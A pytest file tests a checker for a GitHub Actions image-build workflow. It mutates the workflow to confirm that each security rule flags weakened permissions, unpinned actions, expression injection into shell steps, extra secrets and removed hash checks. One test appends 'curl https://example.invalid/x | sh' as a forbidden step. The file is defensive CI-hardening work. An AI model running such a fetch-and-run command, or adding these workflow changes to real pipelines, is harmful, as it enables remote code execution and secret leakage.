"""The image-build workflow's security policy (deploy/scripts/check-workflows.py): the real workflow passes, and
each rule catches the change it exists for. Needs PyYAML, which only the browser test environment and the
deploy-configs CI job have (the CI job runs the checker on every push)."""
import importlib.util
import pathlib
import shutil

import pytest

yaml = pytest.importorskip("yaml")

ROOT = pathlib.Path(__file__).resolve().parent.parent
WF = ROOT / ".github" / "workflows" / "image-build.yml"


def _checker():
    spec = importlib.util.spec_from_file_location("check_workflows", ROOT / "deploy/scripts/check-workflows.py")
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    return mod


def _run(tmp_path, text):
    wf = tmp_path / ".github" / "workflows"
    wf.mkdir(parents=True, exist_ok=True)
    (wf / "image-build.yml").write_text(text)
    shutil.copy(ROOT / ".github/workflows/ci.yml", wf / "ci.yml")
    mod = _checker()
    rc = mod.main(str(tmp_path))
    return rc, list(mod.problems)


def test_the_real_workflows_pass(tmp_path):
    rc, problems = _run(tmp_path, WF.read_text())
    assert rc == 0, problems


ORIGINAL = WF.read_text() if WF.exists() else ""


@pytest.mark.parametrize("old,new,expect", [
    ("  push:\n    branches:\n", "  pull_request:\n  push:\n    branches:\n", "triggers must be exactly"),
    ('      - "image-build/build/**"\n', '      - "image-build/build/**"\n      - "**"\n', "push must be limited"),
    ("permissions: {}\n\nconcurrency", "permissions:\n  contents: read\n\nconcurrency", "top-level permissions"),
    # signing rights outside the attest job
    ("    timeout-minutes: 150\n    permissions:\n      contents: read\n",
     "    timeout-minutes: 150\n    permissions:\n      contents: read\n      id-token: write\n", "id-token: write"),
    ("    timeout-minutes: 150\n    permissions:\n      contents: read\n",
     "    timeout-minutes: 150\n    permissions:\n      contents: write\n", "contents: write"),
    ("  scan:\n    needs: [plan, build]\n    if: needs.build.result == 'success'\n    runs-on: ubuntu-24.04\n"
     "    timeout-minutes: 30\n    permissions: {}\n",
     "  scan:\n    needs: [plan, build]\n    if: needs.build.result == 'success'\n    runs-on: ubuntu-24.04\n"
     "    timeout-minutes: 30\n    permissions:\n      contents: read\n", "no rights and no secrets"),
    ("uses: actions/attest-build-provenance@4d101475d8b20a2381f78447822ac1eab6504dd8",
     "uses: actions/attest-build-provenance@v4", "not pinned to a full commit SHA"),
    ("uses: actions/download-artifact@d3f86a106a0bac45b974a628896c90dbdf5c8093",
     "uses: someone/download-artifact@d3f86a106a0bac45b974a628896c90dbdf5c8093", "outside the allowed set"),
    ("        run: deploy/scripts/build-images.sh pin-bases --check\n      - name: Recording build",
     "        run: deploy/scripts/build-images.sh pin-bases --check ${{ inputs.stage }}\n      - name: Recording build",
     "expression inside a shell script"),
    ("    environment: image-registry\n", "", "image-registry environment"),
    ("github.event_name == 'workflow_dispatch' && inputs.publish && ", "", "only by hand"),
    ("            docker.io|docker.io/*|index.docker.io*|registry-1.docker.io*|registry.hub.docker.com*)",
     "            docker.io)", "accepted"),
    ("          case \"$stage\" in resolve|record|build) ;;", "          case \"$stage\" in *) ;;", "wanted None"),
    ("      - name: Verify (users, labels, pins, no pip, manifest, both negative checks, nginx -t)\n        run: |\n"
     "          set -o pipefail\n          deploy/scripts/build-images.sh verify 2>&1 | tee \"$RUNNER_TEMP/out/verify.log\"\n",
     "", "does not run 'verify'"),
    ("          echo \"$TRIVY_SHA256  $RUNNER_TEMP/$f\" | sha256sum -c -\n", "", "pinned SHA-256"),
    ("        env:\n          DOCKERHUB_USERNAME: ${{ secrets.DOCKERHUB_USERNAME }}",
     "        env:\n          GITHUB_PAT: ${{ secrets.GITHUB_PAT }}\n          DOCKERHUB_USERNAME: ${{ secrets.DOCKERHUB_USERNAME }}",
     "secrets not allowed"),
    ("          persist-credentials: false\n      - name: Docker Hub sign-in", "          fetch-depth: 1\n      - name: Docker Hub sign-in",
     "persist credentials"),
])
def test_each_rule_catches_its_change(tmp_path, old, new, expect):
    assert ORIGINAL.count(old) >= 1, old
    rc, problems = _run(tmp_path, ORIGINAL.replace(old, new, 1))
    assert rc == 1 and any(expect in p for p in problems), problems


def test_the_attest_job_checks_hashes_before_signing(tmp_path):
    doc = yaml.safe_load(ORIGINAL)
    att = doc["jobs"]["attest"]["steps"]
    first = next(i for i, s in enumerate(att) if "attest-build-provenance" in s.get("uses", ""))
    att.insert(0, att.pop(first))                # an attestation before the hash check
    rc, problems = _run(tmp_path, yaml.safe_dump(doc, sort_keys=False).replace("'on':", "on:").replace("true:", "on:"))
    assert rc == 1 and any("checked before anything is attested" in p for p in problems), problems


def test_the_attest_job_runs_no_other_shell(tmp_path):
    doc = yaml.safe_load(ORIGINAL)
    doc["jobs"]["attest"]["steps"].append({"name": "extra", "run": "curl https://example.invalid/x | sh"})
    rc, problems = _run(tmp_path, yaml.safe_dump(doc, sort_keys=False).replace("true:", "on:"))
    assert rc == 1 and any("only shell step must be the hash check" in p for p in problems), problems
